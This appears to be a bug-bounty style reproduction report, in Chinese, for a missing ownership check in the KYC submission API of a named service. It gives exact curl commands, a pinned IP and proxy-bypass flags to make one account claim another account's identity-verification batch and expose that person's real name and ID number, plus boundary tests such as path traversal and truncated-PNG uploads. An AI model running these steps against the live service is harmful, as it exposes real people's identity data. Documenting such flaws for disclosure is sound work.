# truoux/turstatic KYC 提交按 batchId 跨账号归属校验缺失

## 前置
- 两个自建低权账号 A（验证者）/ B（受害者），各自身份未认证（profile.data=0）
- 可直连 `api.turstatic.com`（平台 mitm 代理对该域 TLS 握手异常 = 假阴性），
  建议 `--resolve api.turstatic.com:443:13.228.139.150 -H 'Host: api.turstatic.com'`
- 一张 PNG（≥8 字节魔数即可，服务端只校验文件头不做解码）

## 复现四步
```bash
H=api.turstatic.com; IP=13.228.139.150
C=(--noproxy '*' -sk --http1.1 --resolve $H:443:$IP -H "Host: $H" -H 'Content-Type: application/json')

# ① B 申请上传凭据（拿 batchId + 三个 fileKey 的预签名 PUT）
curl "${C[@]}" -H "Authorization: Bearer <B token>" -d '{"action":"idVerification",
  "fileKeys":["IDCard_Front","IDCard_Back","HoldingPhoto"]}' https://$H/api/v1/upload/request
# → 200 errcode 0，data.batchId=<32hex>，URL 形如 staging/id-verfication/<batchId>/idcard_front

# ② B 把三张图 PUT 上去（ETag 应等于本地 md5）
for u in <三个预签名 URL>; do curl -sk --noproxy '*' -X PUT -T p1.png "$u"; done

# ③ A 用 B 的 batchId 提交（关键：不校验归属）
curl "${C[@]}" -H "Authorization: Bearer <A token>" \
  -d '{"batchId":"<B 的 32hex>","fileKeys":["IDCard_Front","IDCard_Back","HoldingPhoto"]}' \
  https://$H/api/v1/identityverification          # → 200 errcode 0（重复发逐字节一致）

# ④ A 读自己的 profile：被写入了 B 的实名
curl "${C[@]}" -H "Authorization: Bearer <A token>" https://$H/api/v1/identityverification
# → {"RealName":"<B 的姓名>","IDNumber":"A1***567","Type":1,"data":1}
```

反向（B 提交 A 的 batch）同样成功 ⇒ 双向可复现。

## 判据
- 提交返回 `errcode 0`，且提交方 `GET /api/v1/identityverification` 从 `data:0` 变 `data:1` 并回显对方 RealName/IDNumber
- `verifiedLevel` 仍为 0（需人工审核），**不要说成"即时过 KYC"**
- 匿名提交 → 401；非 32hex / 路径穿越 → `invalid_batch_id`（只校验格式不校验归属）

## 边界与常见失败
- KYC 图本身无可匿名读回：`/api/hdimage?id=id-verfication%2F...` → 400 前缀白名单拒；
  `cdn.turstatic.com/staging/...` 无签名 → 403 MissingKey；预签名 PUT URL 做 GET → 403 AccessDenied
- 内容校验只查 8 字节魔数，截断 PNG 也能过
- 跨 action 命名空间（拿 c2cMerchant 的 batch 提交 idVerification）→ `storage_metadata_not_found`
- fileKey 大小写不敏感；含 `/` 或 `..` → `invalid file keys`